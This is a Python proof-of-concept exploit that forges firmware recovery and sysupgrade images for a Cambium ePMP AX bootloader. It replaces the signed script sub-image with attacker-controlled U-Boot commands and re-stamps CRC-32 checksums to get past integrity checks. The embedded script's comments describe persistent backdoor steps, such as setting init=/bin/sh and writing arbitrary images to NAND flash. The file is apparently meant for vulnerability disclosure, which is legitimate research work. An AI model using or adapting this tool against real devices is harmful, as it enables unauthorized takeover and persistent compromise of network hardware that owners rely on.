#!/usr/bin/env python3
"""Build a forged recovery image for the Cambium ePMP AX 5.6.0 U-Boot web-failsafe mode.

Only keyless CRC-32 values are needed; no vendor secret is used.  The stock `manifest`
sub-image is copied verbatim (so its CRC-32 and the "Supported SKU" line stay valid) and the
`script` sub-image - the hush script the bootloader runs through
`run_command("setenv imgaddr 0x44000000&&source $imgaddr:script")` - is replaced by
attacker-controlled text.

Usage:
  build_forged_recovery_image.py <stock.img> <out.img> [--patch-full]
                                 [--bad-crc] [--bad-sku] [--script <file>]
    --patch-full : keep every stock sub-image and swap only the script (same size as stock image)
    --bad-crc    : negative control, leave the stale CRC-32 on the replaced script
    --bad-sku    : negative control, manifest lists an unsupported SKU
"""
import hashlib
import struct
import sys
import zlib

sys.path.insert(0, __file__.rsplit("/", 1)[0])
from fit_tool import FIT, build_fdt, parse_manifest  # noqa: E402

ATTACKER_SCRIPT = r"""# --- attacker-controlled replacement for flash.scr (CVE PoC, harmless demo) ---------------
# This text is executed by the vendor U-Boot hush shell after the web-failsafe upload:
#     run_command("setenv imgaddr 0x44000000&&source $imgaddr:script")
echo "################################################################"
echo "# CVE-PoC: UNSIGNED attacker-controlled U-Boot script is running #"
echo "# checks passed: fit_check_format + crc32(manifest) + machid-list #"
echo "################################################################"
# From here the attacker has full bootloader privileges, e.g. a persistent backdoor that
# leaves the DSA-signed rootfs untouched (NOT executed by this PoC):
#   setenv bootargs '${bootargs} init=/bin/sh'
#   saveenv
# or write an arbitrary image anywhere in flash / NAND:
#   imxtract $imgaddr evil-root; nand write $fileaddr 0x03500000 0x00440000
echo 'For correct work reboot board with "reset" command'
exit 0
"""


def crc32(b):
    return struct.pack(">I", zlib.crc32(b) & 0xFFFFFFFF)


def make(nodes, path, data, hash_name, bad_crc=False, stale=None):
    """set node data and its crc32 hash sub-node value"""
    nodes[path]["data"] = data
    h = path + "/" + hash_name
    if h not in nodes:
        raise SystemExit("expected hash sub-node %s in stock image" % h)
    nodes[h]["algo"] = b"crc32\0"
    nodes[h]["value"] = stale if bad_crc else crc32(data)


def main():
    stock, out = sys.argv[1], sys.argv[2]
    opts = sys.argv[3:]
    if "--sysupgrade" in opts:
        # LuCI "Backup / Flash Firmware" -> /sbin/sysupgrade: platform_check_image() only asks for
        # a sub-image whose name starts with "ubi" - no hash, no signature.  One fake section is enough.
        marker = b"CVE-PoC backdoored rootfs - marker payload, not working firmware\n" * 16
        blob = build_fdt({
            "/": {"timestamp": FIT(stock).nodes["/"].get("timestamp", b"\0" * 4),
                  "description": b"PoC image for the sysupgrade path (unsigned)\0"},
            "/images": {},
            "/images/ubi-evil": {"description": b"backdoored-rootfs (PoC marker)\0", "data": marker,
                                 "type": b"firmware\0", "arch": b"arm\0", "os": b"linux\0",
                                 "compression": b"none\0"},
            "/images/ubi-evil/hash@1": {"value": crc32(marker), "algo": b"crc32\0"},
        })
        open(out, "wb").write(blob)
        print("forged sysupgrade image: %s (%d bytes) sha256=%s" % (
            out, len(blob), hashlib.sha256(blob).hexdigest()))
        return
    patch_full = "--patch-full" in opts
    bad_crc = "--bad-crc" in opts
    bad_sku = "--bad-sku" in opts
    script = ATTACKER_SCRIPT.encode()
    if "--script" in opts:
        script = open(opts[opts.index("--script") + 1], "rb").read()
    fit = FIT(stock)
    nodes = {p: dict(v) for p, v in fit.nodes.items()}
    order = [p for p in fit.order]
    s = "/images/script"
    old_script_crc = nodes[s + "/hash@1"]["value"]
    if "--tamper-ubi" not in opts:
        make(nodes, s, script, "hash@1", bad_crc=bad_crc, stale=old_script_crc)
    if bad_sku:
        m = fit.image_data("manifest").decode("latin1")
        lines = []
        for line in m.splitlines():
            if line.startswith("Supported SKU="):
                line = "Supported SKU=1;"
            lines.append(line)
        make(nodes, "/images/manifest", "\n".join(lines).encode(), "hash@1")
    if "--tamper-ubi" in opts:
        # full vendor layout, one byte of the DSA-signed rootfs payload flipped (CRC-32 re-stamped, the
        # signed manifest is left untouched) -> only an authenticating verifier can notice this
        ubi = [n for n in fit.images() if n.startswith("/images/ubi-")][0]
        data = bytearray(fit.image_data(ubi[8:]))
        data[-1] ^= 0xFF
        make(nodes, ubi, bytes(data), "hash@1")
        patch_full = True
        label = "tampered"
    if patch_full:
        blob = build_fdt({p: nodes[p] for p in order})
    else:
        # minimal upload: only what the recovery path needs (manifest for the checks, script to run)
        keep = ["/", "/images", s, s + "/hash@1", "/images/manifest", "/images/manifest/hash@1"]
        blob = build_fdt({p: nodes[p] for p in keep})
    with open(out, "wb") as fh:
        fh.write(blob)
    chk = FIT(blob)
    print("forged image      : %s (%d bytes) sha256=%s" % (out, len(blob), hashlib.sha256(blob).hexdigest()))
    print("  sub-images      : %s" % [n[len("/images/"):] for n in chk.images()])
    full = len(list(chk.images())) > 6
    for n in chk.images():
        d = chk.image_data(n[len("/images/"):])
        for h in chk.children(n):
            if full and n[len("/images/"):] not in ("script", "manifest", "ubi-" + "x") \
                    and not n.startswith("/images/ubi-"):
                continue
            print("  %-8s algo=%-5s stored=%s computed=%s  %s" % (
                n[len("/images/"):], chk.prop(h, "algo"), chk.nodes[h]["value"].hex(), crc32(d).hex(),
                "OK" if chk.nodes[h]["value"] == crc32(d) else "MISMATCH (negative control)"))
    print("  script sha256   : stock=%s image=%s" % (
        hashlib.sha256(fit.image_data("script")).hexdigest()[:16],
        hashlib.sha256(chk.image_data("script")).hexdigest()[:16]))
    meta, files = parse_manifest(chk.image_data("manifest").decode("latin1"))
    print("  manifest        : 'flash.scr' listed in signed digest table: %s; Supported SKU=%s" % (
        any("flash" in n for n, _ in files), meta["Supported SKU"][:47] + "..."))


if __name__ == "__main__":
    main()
